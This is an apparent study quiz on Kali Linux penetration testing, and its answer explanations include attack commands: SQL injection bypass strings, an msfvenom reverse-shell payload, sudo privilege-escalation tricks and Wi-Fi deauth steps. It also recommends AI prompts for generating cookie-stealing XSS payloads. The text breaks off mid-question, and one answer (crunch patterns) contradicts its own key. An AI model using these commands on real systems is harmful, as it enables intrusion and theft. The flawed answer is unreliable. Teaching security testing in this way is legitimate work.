# 📝 Assessment Quizzes: Kali Linux Edition

> **90 multiple-choice questions across 9 modules** — test your knowledge, identify gaps, and validate your learning.

---

## 📋 How to Use

1. Take the quiz AFTER completing each module
2. Mark your answers, then check against the answer key
3. Read explanations for any questions you got wrong
4. Re-study weak areas before moving to the next module
5. Retake quizzes until you score 80%+ before advancing

---

## Module 01: Foundations & Pre-Requisites

### Question 1 — Theory
**What does the "C" in the CIA Triad stand for?**

A) Confidentiality  
B) Control  
C) Compliance  
D) Certification  

<details><summary>Answer & Explanation</summary>

**✅ A) Confidentiality**

The CIA Triad is the foundation of cybersecurity: **Confidentiality** (only authorized access), **Integrity** (data not tampered), **Availability** (systems accessible when needed). Think of it as a castle: confidentiality = locks on doors, integrity = seals on documents, availability = the drawbridge works.

</details>

---

### Question 2 — Linux Commands
**You need to find all files with the .conf extension in /etc that were modified in the last 7 days. Which command?**

A) `ls -la /etc/*.conf`  
B) `find /etc -name "*.conf" -mtime -7`  
C) `grep -r "*.conf" /etc`  
D) `locate *.conf /etc`  

<details><summary>Answer & Explanation</summary>

**✅ B) `find /etc -name "*.conf" -mtime -7`**

`find` is the tool for searching the filesystem. `-name` matches the filename pattern, `-mtime -7` finds files modified within the last 7 days. `ls` only lists the current directory, `grep` searches file contents (not filenames), and `locate` uses an index that may be outdated.

</details>

---

### Question 3 — Permissions
**A file has permissions `-rwxr-x---`. Who can execute this file?**

A) Only the owner  
B) The owner and group members  
C) Everyone on the system  
D) Only root  

<details><summary>Answer & Explanation</summary>

**✅ B) The owner and group members**

Breakdown: `-rwx` (owner: read, write, execute) `r-x` (group: read, execute) `---` (others: nothing). The `x` bit lets you execute it. The owner AND group members can execute. Others cannot.

</details>

---

### Question 4 — Networking
**Which OSI layer does TCP operate at?**

A) Layer 2 — Data Link  
B) Layer 3 — Network  
C) Layer 4 — Transport  
D) Layer 7 — Application  

<details><summary>Answer & Explanation</summary>

**✅ C) Layer 4 — Transport**

TCP (Transmission Control Protocol) operates at Layer 4, the Transport layer. Layer 3 is IP (addressing/routing). Layer 2 is Ethernet/MAC addresses. Layer 7 is HTTP, DNS, SSH, etc. TCP ensures reliable, ordered delivery with the three-way handshake (SYN → SYN-ACK → ACK).

</details>

---

### Question 5 — Port Numbers
**What is the default port for SSH?**

A) 21  
B) 22  
C) 23  
D) 443  

<details><summary>Answer & Explanation</summary>

**✅ B) 22**

Essential port numbers: 21=FTP, 22=SSH, 23=Telnet, 25=SMTP, 53=DNS, 80=HTTP, 443=HTTPS, 445=SMB, 3306=MySQL, 3389=RDP. SSH provides encrypted remote shell access — critical for secure admin.

</details>

---

### Question 6 — Scripting
**You need to connect to a server on port 80 and send an HTTP GET request. Which Python library is most appropriate?**

A) `os`  
B) `subprocess`  
C) `socket`  
D) `json`  

<details><summary>Answer & Explanation</summary>

**✅ C) `socket`**

For raw TCP connections at the port level, `socket` is the right choice. While `requests` would be even easier for HTTP, `socket` gives you low-level control. Example: `s = socket.socket(); s.connect(('target', 80)); s.send(b'GET / HTTP/1.0\r\n\r\n')`

</details>

---

### Question 7 — Lab Setup
**In a VirtualBox lab with Kali and Metasploitable, which network mode lets both VMs communicate while isolating them from your host's network?**

A) NAT  
B) Bridged Adapter  
C) Host-Only Adapter  
D) Internal Network  

<details><summary>Answer & Explanation</summary>

**✅ C) Host-Only Adapter**

**Host-Only** creates a private network between host and guest VMs. NAT shares the host's IP (VMs can't directly see each other). Bridged puts VMs on the same network as your host (less isolated). Internal Network is VM-to-VM only (host excluded).

</details>

---

### Question 8 — Command Usage
**What does `ps aux | grep "^root"` do?**

A) Lists all processes and searches for "root" anywhere in the output  
B) Kills all root processes  
C) Shows only processes owned by root  
D) Lists files owned by root  

<details><summary>Answer & Explanation</summary>

**✅ C) Shows only processes owned by root**

`ps aux` lists ALL running processes. `|` pipes output to `grep`. `^root` matches lines STARTING with "root" — which is the first column (the owner). This effectively filters to show only root-owned processes. The `^` is critical — without it, it would match "root" anywhere.

</details>

---

### Question 9 — File Operations
**What does `chmod 600 secret.txt` do?**

A) Makes the file executable for everyone  
B) Grants everyone full access  
C) Deletes the file  
D) Makes the file readable/writable only by the owner  

<details><summary>Answer & Explanation</summary>

**✅ D) Makes the file readable/writable only by the owner**

Permission numbers: 4=read, 2=write, 1=execute. 600 = 6 (read+write) for owner + 0 (nothing) for group + 0 (nothing) for others. This is the most restrictive permission that still lets the owner use the file.

</details>

---

### Question 10 — AI Tools
**Which free AI tool generates shell commands from natural language descriptions?**

A) Burp Suite  
B) Wireshark  
C) ShellGPT  
D) Metasploit  

<details><summary>Answer & Explanation</summary>

**✅ C) ShellGPT (`sgpt`)**

ShellGPT (pip install shell-gpt) converts plain English to terminal commands. Example: `sgpt "scan all open ports on 192.168.1.1 and save to file"` generates the nmap command. It integrates ChatGPT into your terminal workflow.

</details>

---

## Module 02: Information Gathering & Reconnaissance

### Question 1 — Theory
**What is the primary difference between passive and active reconnaissance?**

A) Passive does NOT directly interact with the target; active does  
B) Passive uses tools; active uses manual methods  
C) Passive is illegal; active is legal  
D) Passive is faster than active  

<details><summary>Answer & Explanation</summary>

**✅ A) Passive does NOT directly interact with the target; active does**

Passive recon gathers information from public sources (WHOIS, Shodan, crt.sh) without sending packets to the target. Active recon sends probes (Nmap, DNS queries directly to their servers). Active recon leaves logs; passive does not. Both can be legal with authorization.

</details>

---

### Question 2 — Nmap
**Which Nmap scan type sends only a SYN packet and never completes the TCP handshake?**

A) `-sT` (TCP Connect)  
B) `-sU` (UDP Scan)  
C) `-sS` (SYN Stealth)  
D) `-sP` (Ping Scan)  

<details><summary>Answer & Explanation</summary>

**✅ C) `-sS` (SYN Stealth)**

SYN stealth sends SYN, receives SYN-ACK, then sends RST (reset) instead of completing the handshake with ACK. This is faster and harder for some IDS/IPS systems to detect. TCP Connect (`-sT`) completes the full handshake, which is logged by applications. SYN stealth requires root privileges.

</details>

---

### Question 3 — OSINT
**Which tool is specifically designed for harvesting email addresses from public sources?**

A) Nmap  
B) theHarvester  
C) Nikto  
D) John the Ripper  

<details><summary>Answer & Explanation</summary>

**✅ B) theHarvester**

`theHarvester` gathers emails, names, subdomains, IPs, and URLs from public sources like Google, LinkedIn, and Shodan. Usage: `theHarvester -d target.com -b google,linkedin`. This is passive recon — no direct contact with the target.

</details>

---

### Question 4 — Service Detection
**What does `nmap -sV 192.168.1.1` do?**

A) SYN stealth scan  
B) OS fingerprinting  
C) Vulnerability scanning  
D) Service/version detection  

<details><summary>Answer & Explanation</summary>

**✅ D) Service/version detection**

`-sV` probes open ports to determine what service is running and its version. Example: instead of just "port 80 open," it returns "Apache 2.4.7." Version detection sends additional probes beyond port discovery. Combine with `--version-intensity 9` for aggressive detection.

</details>

---

### Question 5 — DNS
**What does a successful DNS zone transfer (AXFR) reveal?**

A) All user passwords  
B) The complete list of DNS records for a domain  
C) The physical location of the servers  
D) The server's SSL certificate  

<details><summary>Answer & Explanation</summary>

**✅ B) The complete list of DNS records for a domain**

A zone transfer copies the entire DNS zone — all A, MX, NS, CNAME, TXT records. This reveals subdomains, mail servers, and internal infrastructure. Test with: `dig axfr @ns1.target.com target.com`. Properly configured DNS servers should RESTRICT zone transfers to authorized secondary servers only.

</details>

---

### Question 6 — WHOIS
**What information does a WHOIS lookup typically NOT provide?**

A) The domain's current web hosting server OS  
B) Registrar information  
C) Domain registration date  
D) Registrant contact info (if not privacy-protected)  

<details><summary>Answer & Explanation</summary>

**✅ A) The domain's current web hosting server OS**

WHOIS tells you WHO owns the domain — registrar, creation/expiration dates, nameservers, and registrant contact (unless privacy-protected). It does NOT tell you what OS the web server runs. You'd need active recon (Nmap, whatweb) or passive analysis (Shodan, BuiltWith) for that.

</details>

---

### Question 7 — Stealth Scanning
**Which Nmap timing template is slowest and best for IDS evasion?**

A) `-T1` (Sneaky)  
B) `-T3` (Normal)  
C) `-T0` (Paranoid)  
D) `-T5` (Insane)  

<details><summary>Answer & Explanation</summary>

**✅ C) `-T0` (Paranoid)**

Timing templates: T0 (Paranoid, 5 min between probes), T1 (Sneaky, 15 sec), T2 (Polite, 0.4 sec), T3 (Normal, default), T4 (Aggressive, 10ms), T5 (Insane, 5ms). T0 is EXTREMELY slow — a full port scan could take weeks. For stealth, T1 or T2 is usually sufficient.

</details>

---

### Question 8 — SMB Enumeration
**Which tool provides comprehensive SMB enumeration including users, shares, OS info, and group membership?**

A) `nmap --script smb-vuln-ms17-010`  
B) `gobuster`  
C) `theHarvester`  
D) `enum4linux`  

<details><summary>Answer & Explanation</summary>

**✅ D) `enum4linux`**

`enum4linux -a target` performs full SMB enumeration: users, shares, password policy, OS info, groups, and printer info. It's essentially a wrapper around Samba tools (nmblookup, net, rpcclient, smbclient). Critical for Windows/Active Directory recon.

</details>

---

### Question 9 — Subdomain Discovery
**Which free service discovers subdomains by checking SSL/TLS certificate transparency logs?**

A) Shodan  
B) crt.sh  
C) VirusTotal  
D) Have I Been Pwned  

<details><summary>Answer & Explanation</summary>

**✅ B) crt.sh**

Certificate Transparency (CT) logs record every SSL certificate issued. crt.sh queries these logs: `https://crt.sh/?q=%25.target.com`. This reveals subdomains that may not be in DNS or search results — including internal/testing domains. It's 100% passive.

</details>

---

### Question 10 — AI for Recon
**What is the best AI prompt for analyzing Nmap results?**

A) "Tell me if this server is online"  
B) "You are a senior penetration tester. Analyze this Nmap output and explain what each open service is, which are most likely vulnerable, and my next recon steps: [PASTE NMAP]"  
C) "Hack this target for me"  
D) "Is port 80 open?"  

<details><summary>Answer & Explanation</summary>

**✅ B) Role-based prompt with context and specific instructions**

The best AI prompts establish a role (senior pentester), provide context (the actual Nmap output), and ask for specific analysis (services, vulnerabilities, next steps). Vague prompts produce vague answers. Always paste the actual command output for AI to analyze.

</details>

---

## Module 03: Vulnerability Analysis & Scanning

### Question 1 — CVE/CVSS
**A vulnerability with a CVSS score of 9.5 is classified as?**

A) Low  
B) Medium  
C) High  
D) Critical  

<details><summary>Answer & Explanation</summary>

**✅ D) Critical**

CVSS ranges: 0.1-3.9 = Low, 4.0-6.9 = Medium, 7.0-8.9 = High, 9.0-10.0 = Critical. A 9.5 means patch IMMEDIATELY — this is likely remotely exploitable with no authentication needed and high impact. Think Log4Shell (CVSS 10.0).

</details>

---

### Question 2 — Scanner Knowledge
**Which is a free, open-source alternative to Nessus for vulnerability scanning?**

A) OpenVAS / Greenbone  
B) Burp Suite  
C) Wireshark  
D) SQLMap  

<details><summary>Answer & Explanation</summary>

**✅ A) OpenVAS / Greenbone**

OpenVAS (now called Greenbone Vulnerability Manager) is the leading free alternative to Nessus. It provides full network vulnerability scanning with a web interface. Install on Kali: `sudo apt install openvas && sudo gvm-setup`. Nessus Essentials is also free for up to 16 IPs.

</details>

---

### Question 3 — False Positives
**A scanner reports Apache 2.4.7 as vulnerable to CVE-2023-XXXX, but manual testing shows it's not exploitable. This is most likely a:**

A) True Positive  
B) True Negative  
C) False Positive  
D) False Negative  

<details><summary>Answer & Explanation</summary>

**✅ C) False Positive**

The scanner flagged a vulnerability that doesn't exist. Common cause: Linux distributions (Ubuntu, RHEL) backport security patches without changing the version number. The scanner sees "2.4.7" and assumes it's vulnerable, but the fix was applied. ALWAYS manually verify critical/high findings before reporting.

</details>

---

### Question 4 — Nikto
**What does Nikto primarily scan?**

A) Network ports  
B) Web servers for misconfigurations and outdated software  
C) Windows Active Directory  
D) Wi-Fi networks  

<details><summary>Answer & Explanation</summary>

**✅ B) Web servers for misconfigurations and outdated software**

Nikto is a web server scanner that checks for: outdated server software, dangerous files/CGIs, server misconfigurations, and known vulnerabilities. Usage: `nikto -h http://target`. It's noisy (easy to detect), so use it in lab environments or when stealth isn't required.

</details>

---

### Question 5 — searchsploit
**The `searchsploit -m` flag does what?**

A) Searches for Metasploit modules  
B) Mirrors (copies) an exploit to your current directory  
C) Modifies an exploit for your target  
D) Runs the exploit immediately  

<details><summary>Answer & Explanation</summary>

**✅ B) Mirrors (copies) an exploit to your current directory**

`searchsploit -m exploits/linux/remote/49757.py` copies the exploit from Exploit-DB's local database to your working directory. This lets you examine, modify, and run it. Use `-x` to examine without copying. Use `-u` to update the database first.

</details>

---

### Question 6 — Nmap NSE
**Which Nmap command runs vulnerability-specific scripts?**

A) `nmap -sV target`  
B) `nmap -A target`  
C) `nmap -sn target`  
D) `nmap --script vuln target`  

<details><summary>Answer & Explanation</summary>

**✅ D) `nmap --script vuln target`**

The `--script vuln` flag runs all NSE scripts in the "vuln" category — checking for known vulnerabilities like Heartbleed, Shellshock, EternalBlue, etc. `-sV` only detects versions. `-A` is aggressive (OS + version + scripts + traceroute). `-sn` is a ping sweep only.

</details>

---

### Question 7 — Risk Prioritization
**During a pentest, you find: (1) SQL injection on a public login page, (2) weak SSH MAC algorithms, (3) exposed phpinfo.php. Which is the highest priority?**

A) The SQL injection on the public login page  
B) Weak SSH MAC algorithms  
C) Exposed phpinfo.php  
D) All are equal priority  

<details><summary>Answer & Explanation</summary>

**✅ A) The SQL injection on the public login page**

SQL injection on a PUBLIC-facing authentication endpoint is critical — it's externally accessible, can lead to complete database compromise including credentials, and impacts all users. Weak SSH MAC algorithms are internal and require authenticated access. phpinfo.php leaks information but doesn't directly grant access. Always prioritize external, unauthenticated, high-impact vulnerabilities.

</details>

---

### Question 8 — CVE Structure
**In CVE-2024-12345, what does "2024" represent?**

A) The severity score  
B) The year the CVE was assigned  
C) The number of affected systems  
D) The CVSS version  

<details><summary>Answer & Explanation</summary>

**✅ B) The year the CVE was assigned**

CVE format: CVE-YYYY-NNNNN. The first part is the year the CVE ID was assigned or reserved. The second part is a unique sequential number. Note: this is the year of ASSIGNMENT, not necessarily the year of discovery or the year the vulnerability was introduced.

</details>

---

### Question 9 — Vulnerability Management
**The vulnerability management lifecycle consists of which four phases?**

A) Scan → Exploit → Report → Profit  
B) Asset Discovery → Scan → Assess & Prioritize → Remediate (then Verify)  
C) Recon → Scan → Attack → Exfiltrate  
D) Install → Configure → Run → Monitor  

<details><summary>Answer & Explanation</summary>

**✅ B) Asset Discovery → Scan → Assess & Prioritize → Remediate (then Verify)**

The cycle: 1) Discover what assets you have, 2) Scan them for vulnerabilities, 3) Assess the findings and prioritize by risk, 4) Remediate (patch/fix/mitigate), then VERIFY the fix worked and loop back. This is a continuous process, not a one-time event.

</details>

---

### Question 10 — AI for Vuln Analysis
**When using AI to analyze scanner output, what's the most important precaution?**

A) Always trust the AI's assessment over your own  
B) Feed raw output directly without anonymization  
C) Manually verify AI-suggested findings before reporting  
D) Skip manual verification if the AI sounds confident  

<details><summary>Answer & Explanation</summary>

**✅ C) Manually verify AI-suggested findings before reporting**

AI can produce hallucinations, misinterpret data, or miss context. Always verify AI analysis manually — especially for critical/high findings. Never input client data, real IPs, or PII into public AI tools. Use AI to accelerate triage, not replace human judgment.

</details>

---

## Module 04: Web Application Security

### Question 1 — OWASP Top 10
**Which OWASP Top 10 category includes SQL injection, XSS, and command injection?**

A) A03: Injection  
B) A01: Broken Access Control  
C) A05: Security Misconfiguration  
D) A10: SSRF  

<details><summary>Answer & Explanation</summary>

**✅ A) A03: Injection**

A03: Injection covers any vuln where untrusted data is sent to an interpreter — SQL injection (database interpreter), XSS (browser interpreter), command injection (OS shell), LDAP injection, etc. The root cause is failing to separate data from commands. The fix: parameterized queries, output encoding, and input validation.

</details>

---

### Question 2 — SQL Injection
**What happens when you input `admin' --` into a vulnerable login form's username field?**

A) The server crashes  
B) Nothing — this is not a valid injection  
C) You log in as the admin user without needing a password  
D) It creates a new admin account  

<details><summary>Answer & Explanation</summary>

**✅ C) You log in as the admin user without needing a password**

The query `SELECT * FROM users WHERE username='admin' --' AND password='anything'` causes everything after `--` to be treated as a comment. The password check is bypassed. If the 'admin' user exists, you log in as admin. Note: you still need to know a valid username. Use `' OR '1'='1' --` to bypass if you don't know the username.

</details>

---

### Question 3 — Burp Suite
**Which Burp Suite tab lets you manually modify and resend a single HTTP request?**

A) Proxy  
B) Intruder  
C) Sequencer  
D) Repeater  

<details><summary>Answer & Explanation</summary>

**✅ D) Repeater**

Repeater is for manual, iterative testing: capture a request in Proxy, send to Repeater, modify one parameter at a time, and resend. Intruder automates this (sends many requests with varying payloads). Sequencer analyzes token randomness. Proxy is the interception tool.

</details>

---

### Question 4 — XSS Types
**Which type of XSS stores the malicious payload in the server's database, affecting ALL visitors?**

A) Reflected XSS  
B) Stored XSS  
C) DOM-based XSS  
D) Blind XSS  

<details><summary>Answer & Explanation</summary>

**✅ B) Stored XSS**

Stored (or Persistent) XSS means the payload is saved to the database — e.g., injected into a comment field. Every user who views that comment gets exploited. Reflected XSS is in the request (URL parameter), affecting whoever clicks the malicious link. DOM-based XSS is client-side only. Blind XSS is a Stored variant where you don't see the result directly.

</details>

---

### Question 5 — SQLMap
**What does `sqlmap -r request.txt --dbs` do?**

A) Runs all exploits against the database  
B) Dumps all data from the current database  
C) Lists all databases on the server  
D) Resets the database  

<details><summary>Answer & Explanation</summary>

**✅ C) Lists all databases on the server**

`--dbs` enumerates database names. The full SQLMap workflow: `--dbs` → find database → `-D dbname --tables` → find table → `-D dbname -T users --columns` → find columns → `-C user,pass --dump` → extract data. Use `-r request.txt` to load a saved Burp request instead of specifying the URL manually.

</details>

---

### Question 6 — HTTP Status Codes
**A web application returns HTTP 403 when you try to access /admin/. What does this mean?**

A) Access is forbidden — the resource exists but you're not authorized  
B) The page doesn't exist  
C) The server is down  
D) The request was malformed  

<details><summary>Answer & Explanation</summary>

**✅ A) Access is forbidden — the resource exists but you're not authorized**

Key status codes: 200=OK, 301/302=Redirect, 400=Bad Request, 401=Unauthorized, **403=Forbidden** (you're authenticated but lack permission), 404=Not Found, 500=Internal Server Error. A 403 on /admin/ tells you the endpoint EXISTS (unlike 404) — it's a hint to try privilege escalation or credential discovery.

</details>

---

### Question 7 — DVWA
**What is DVWA (Damn Vulnerable Web Application)?**

A) A commercial penetration testing tool  
B) A database management system  
C) A firewall configuration tool  
D) An intentionally vulnerable web application for practice  

<details><summary>Answer & Explanation</summary>

**✅ D) An intentionally vulnerable web application for practice**

DVWA is a PHP/MySQL web app designed to be hacked. It lets you practice SQL injection, XSS, CSRF, file inclusion, command injection, and more — all in a safe, legal environment. Set difficulty from Low to Impossible. Other practice targets: Metasploitable, WebGoat, Mutillidae, bWAPP.

</details>

---

### Question 8 — CSRF
**What does CSRF (Cross-Site Request Forgery) allow an attacker to do?**

A) Steal cookies from the victim's browser  
B) Force an authenticated victim to perform unwanted actions  
C) Inject SQL into the database  
D) Read server files  

<details><summary>Answer & Explanation</summary>

**✅ B) Force an authenticated victim to perform unwanted actions**

CSRF tricks a logged-in user into unknowingly submitting a request — e.g., transferring money, changing their email, or deleting their account. The attack works because the browser automatically includes the user's session cookies. Mitigation: CSRF tokens, SameSite cookies, and requiring re-authentication for sensitive actions.

</details>

---

### Question 9 — OWASP ZAP
**OWASP ZAP's primary advantage over Burp Suite Community Edition is:**

A) Better manual testing interface  
B) More expensive  
C) Free automated active scanning  
D) It only works on Windows  

<details><summary>Answer & Explanation</summary>

**✅ C) Free automated active scanning**

OWASP ZAP includes a free automated vulnerability scanner (spidering + active scanning). Burp Suite Community's scanner is Pro-only. However, Burp has a better manual testing interface (Repeater, Intruder). Use both: ZAP for automated scanning, Burp for manual deep-dives.

</details>

---

### Question 10 — AI for Web App Testing
**What's the best AI prompt approach for generating XSS payloads?**

A) "Write XSS payloads"  
B) "Generate 10 XSS payloads using different HTML tags (<img>, <svg>, <body>), WAF bypass techniques, and different execution methods (onerror, onload). Include a cookie-stealing variant."  
C) "Hack this website for me"  
D) "What is XSS?"  

<details><summary>Answer & Explanation</summary>

**✅ B) Specific, constrained, goal-oriented prompt**

The best prompt specifies: quantity (10), context variety (different tags, contexts), constraints (WAF bypass), and specific goals (cookie-stealing). The more specific your AI prompt, the more useful your output. Vague prompts produce generic, less-useful responses.

</details>

---

## Module 05: Exploitation & Post-Exploitation

### Question 1 — Reverse Shell
**In a reverse shell, which machine initiates the connection?**

A) The target connects back to the attacker  
B) The attacker connects to the target  
C) Both connect simultaneously  
D) A third party relays the connection  

<details><summary>Answer & Explanation</summary>

**✅ A) The target connects back to the attacker**

In a reverse shell: the attacker sets up a listener (`nc -lvnp 4444`), and the target connects OUT to the attacker. This bypasses inbound firewall rules (most firewalls allow outbound connections). A bind shell is the opposite — the target opens a port, and the attacker connects to it.

</details>

---

### Question 2 — Metasploit
**In Metasploit, what does `set RHOSTS 192.168.1.100` configure?**

A) Your attacker machine's IP  
B) The port to listen on  
C) The target machine's IP  
D) The payload type  

<details><summary>Answer & Explanation</summary>

**✅ C) The target machine's IP**

RHOSTS = Remote Host(s) — the TARGET. LHOST = Local Host — YOUR (attacker) IP for reverse connections. RPORT = Remote Port on the target. LPORT = Local Port to listen on. Common mistake: swapping RHOSTS and LHOST. Always double-check before running `exploit`.

</details>

---

### Question 3 — Msfvenom
**Which command creates a Linux reverse shell ELF binary?**

A) `msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.5 -f exe -o shell.exe`  
B) `msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.5 LPORT=4444 -f elf -o shell.elf`  
C) `msfvenom -p php/meterpreter_reverse_tcp LHOST=10.0.0.5 -f raw`  
D) `msfconsole -x "use exploit/multi/handler"`  

<details><summary>Answer & Explanation</summary>

**✅ B) Linux payload in ELF format**

`-p` selects the payload, `-f` sets the output format (elf=Linux executable, exe=Windows, raw, python, php, etc.), `-o` specifies the output file. LHOST is YOUR IP. Always start a listener before delivering the payload: `use exploit/multi/handler` in msfconsole.

</details>

---

### Question 4 — Privilege Escalation
**What does `sudo -l` show?**

A) The last logged-in users  
B) A list of all SUID binaries  
C) The system's sudo version  
D) What commands the current user can run as root with sudo  

<details><summary>Answer & Explanation</summary>

**✅ D) What commands the current user can run as root with sudo**

`sudo -l` lists allowed (and forbidden) sudo commands for the current user. If `(ALL) NOPASSWD: /usr/bin/find` appears, you can run `sudo find / -exec /bin/bash \;` to get a root shell. This is often the FIRST privesc check after getting a shell — it's fast and frequently rewarding.

</details>

---

### Question 5 — Meterpreter
**In Meterpreter, what does `hashdump` do?**

A) Downloads password hashes from a Windows system  
B) Hashes a password  
C) Dumps network packets  
D) Lists running processes  

<details><summary>Answer & Explanation</summary>

**✅ A) Downloads password hashes from a Windows system**

`hashdump` extracts NTLM password hashes from the SAM database on Windows targets. These can be cracked with Hashcat or used directly in pass-the-hash attacks. On Linux targets, you'd manually extract `/etc/shadow` instead since Meterpreter's hashdump is Windows-specific.

</details>

---

### Question 6 — Persistence
**Which is NOT a common Linux persistence technique?**

A) Installing a systemd service  
B) Creating a cron job that runs a reverse shell  
C) Changing the desktop wallpaper to ransomware  
D) Adding an SSH public key to `~/.ssh/authorized_keys`  

<details><summary>Answer & Explanation</summary>

**✅ C) Changing the desktop wallpaper to ransomware**

Persistence means maintaining access after reboots/logouts. Common techniques: SSH keys (connect anytime), cron jobs (@reboot), systemd services, .bashrc modifications, and adding new user accounts. Changing the wallpaper is cosmetic noise, not persistence.

</details>

---

### Question 7 — Pivoting
**What Metasploit module sets up routing through a compromised host to access an internal network?**

A) `post/multi/manage/autoroute`  
B) `exploit/multi/handler`  
C) `auxiliary/scanner/portscan/tcp`  
D) `post/multi/manage/shell_to_meterpreter`  

<details><summary>Answer & Explanation</summary>

**✅ A) `post/multi/manage/autoroute`**

Autoroute adds routes through a compromised Meterpreter session to reach otherwise inaccessible internal networks. Workflow: compromise Host A → `background` → `use post/multi/manage/autoroute` → `set SESSION 1` → `set SUBNET 172.16.0.0/24` → `run`. Now you can scan/attack internal hosts through the pivot.

</details>

---

### Question 8 — GTFOBins
**What is GTFOBins used for?**

A) Finding exploits for Windows systems  
B) Scanning for open ports  
C) Cracking password hashes  
D) Looking up SUID/sudo binary exploitation techniques on Unix  

<details><summary>Answer & Explanation</summary>

**✅ D) Looking up SUID/sudo binary exploitation techniques on Unix**

GTFOBins (gtfobins.github.io) catalogs Unix binaries that can be abused for privilege escalation when they have SUID bit or sudo privileges. Example: if `find` has SUID, GTFOBins shows: `find . -exec /bin/sh -p \; -quit`. LOLBAS is the Windows equivalent.

</details>

---

### Question 9 — Exploit Modules
**In Metasploit, what does `search type:exploit platform:linux samba` do?**

A) Searches the internet for Linux Samba vulnerabilities  
B) Filters Metasploit's module database for Linux Samba exploits  
C) Launches a search engine in your browser  
D) Scans the target for Samba  

<details><summary>Answer & Explanation</summary>

**✅ B) Filters Metasploit's module database for Linux Samba exploits**

Metasploit's `search` command filters its local module database. Key filters: `type:` (exploit, auxiliary, post, payload), `platform:` (linux, windows, multi), `name:`, `cve:`, `rank:` (excellent, great, good). Combine them: `search type:exploit platform:linux rank:excellent`.

</details>

---

### Question 10 — AI for Exploitation
**When using AI to debug a failed Metasploit exploit, what information should you provide?**

A) "My exploit didn't work"  
B) Only the target IP  
C) The exploit module name, options you set, and the exact error message  
D) Just the CVE number  

<details><summary>Answer & Explanation</summary>

**✅ C) The exploit module name, options you set, and the exact error message**

To get useful debugging help from AI, provide: 1) the module path (`exploit/linux/samba/usermap_script`), 2) the output of `show options`, 3) the exact error message, 4) target details (OS version, service version). Without specifics, AI cannot diagnose the problem effectively.

</details>

---

## Module 06: Password & Wireless Attacks

### Question 1 — Hash Identification
**An MD5 hash is typically how many hexadecimal characters?**

A) 32  
B) 16  
C) 64  
D) 128  

<details><summary>Answer & Explanation</summary>

**✅ A) 32**

MD5 produces a 128-bit hash, represented as 32 hexadecimal characters. SHA1 = 40 chars, SHA256 = 64 chars. NTLM = 32 chars (also 128-bit). Quick identification: if it's 32 hex chars, it's probably MD5 or NTLM. Check context (web app = MD5, Windows = NTLM).

</details>

---

### Question 2 — Hashcat Modes
**What Hashcat mode number (-m) is used for raw MD5 hashes?**

A) -m 100  
B) -m 1000  
C) -m 0  
D) -m 22000  

<details><summary>Answer & Explanation</summary>

**✅ C) -m 0**

Common Hashcat modes: 0=MD5, 100=SHA1, 1400=SHA256, 1000=NTLM, 5500=NetNTLMv1, 5600=NetNTLMv2, 22000=WPA-PBKDF2-PMKID+EAPOL. Always check: `hashcat --help | grep -i "<hashtype>"` or visit hashcat.net/wiki for the complete list.

</details>

---

### Question 3 — Dictionary Attack
**What is the primary advantage of Hashcat over John the Ripper?**

A) Hashcat is easier to use  
B) Hashcat is free; John is paid  
C) Hashcat works on macOS; John doesn't  
D) Hashcat uses GPU acceleration for dramatically faster cracking  

<details><summary>Answer & Explanation</summary>

**✅ D) Hashcat uses GPU acceleration for dramatically faster cracking**

Hashcat harnesses GPU parallel processing — it can try millions of passwords per second on a modern GPU. John uses CPU (thousands per second). Both are free and open-source. John auto-detects hash types (easier for beginners); Hashcat requires you to specify the `-m` mode (more powerful).

</details>

---

### Question 4 — Wi-Fi Attacks
**What must you do BEFORE capturing a WPA2 handshake with aircrack-ng?**

A) Crack the password first  
B) Put the wireless interface in monitor mode  
C) Install Windows drivers  
D) Connect to the target network  

<details><summary>Answer & Explanation</summary>

**✅ B) Put the wireless interface in monitor mode**

`airmon-ng start wlan0` puts the card in monitor mode (creates `wlan0mon`). Monitor mode captures ALL wireless frames, not just those addressed to your MAC. Also run `airmon-ng check kill` first to stop interfering processes (NetworkManager, wpa_supplicant). Then capture with `airodump-ng`.

</details>

---

### Question 5 — Wordlists
**What is the rockyou.txt wordlist?**

A) A list of rock band names  
B) A list of geological formations  
C) A famous password wordlist from a real-world data breach  
D) A custom-generated wordlist tool  

<details><summary>Answer & Explanation</summary>

**✅ C) A famous password wordlist from a real-world data breach**

rockyou.txt (~14 million passwords) comes from the 2009 RockYou data breach. It's the most commonly used wordlist for password cracking because it represents real human password choices. Located at `/usr/share/wordlists/rockyou.txt.gz` on Kali (decompress first: `sudo gunzip rockyou.txt.gz`).

</details>

---

### Question 6 — Deauth Attack
**What is the purpose of sending deauthentication packets during a Wi-Fi attack?**

A) To force connected clients to reconnect, capturing the WPA handshake  
B) To crack the Wi-Fi password faster  
C) To permanently disconnect all users  
D) To change the Wi-Fi password  

<details><summary>Answer & Explanation</summary>

**✅ A) To force connected clients to reconnect, capturing the WPA handshake**

`aireplay-ng -0 10 -a <BSSID> -c <CLIENT> wlan0mon` sends 10 deauth packets. Connected clients disconnect and automatically reconnect — during reconnection, the 4-way handshake occurs, which you capture and crack offline. The PMKID attack (hcxdumptool) is an alternative that doesn't require deauth or a connected client.

</details>

---

### Question 7 — Hash Formats
**A hash starting with `$6$` is what type?**

A) MD5  
B) SHA-1  
C) bcrypt  
D) SHA-512 Crypt  

<details><summary>Answer & Explanation</summary>

**✅ D) SHA-512 Crypt**

Unix/Linux crypt hash prefixes: `$1$` = MD5, `$2a$` or `$2b$` = bcrypt, `$5$` = SHA-256, `$6$` = SHA-512. The `$6$` format is used by modern Linux systems for `/etc/shadow` passwords. Hashcat mode: 1800. These are salted and intentionally slow (5,000 rounds by default) to resist brute-force.

</details>

---

### Question 8 — Crunch
**What does `crunch 8 8 -t @@@@#### -o words.txt` generate?**

A) 8-character words starting with "crunch"  
B) 8-character words with 4 lowercase letters followed by 4 digits  
C) 8 random words  
D) 8 copies of the word "crunch"  

<details><summary>Answer & Explanation</summary>

**✅ B) 8-character words with 4 lowercase letters followed by 4 digits**

Crunch patterns: `@` = lowercase letter, `,` = uppercase, `%` = digit, `^` = symbol. So `@@@@####` means 4 lowercase + 4 digits (e.g., `abcd1234`). `-t` sets the pattern. `8 8` = min 8 max 8 chars. Good for targeting known password policies.

</details>

---

### Question 9 — WPA2 vs WPA3
**What is the main security improvement in WPA3 over WPA2?**

A) SAE (Dragonfly handshake) — resistant to offline dictionary attacks  
B) It uses a stronger encryption algorithm (AES-512)  
C) It requires a hardware token  
D) It uses a longer SSID  

<details><summary>Answer & Explanation</summary>
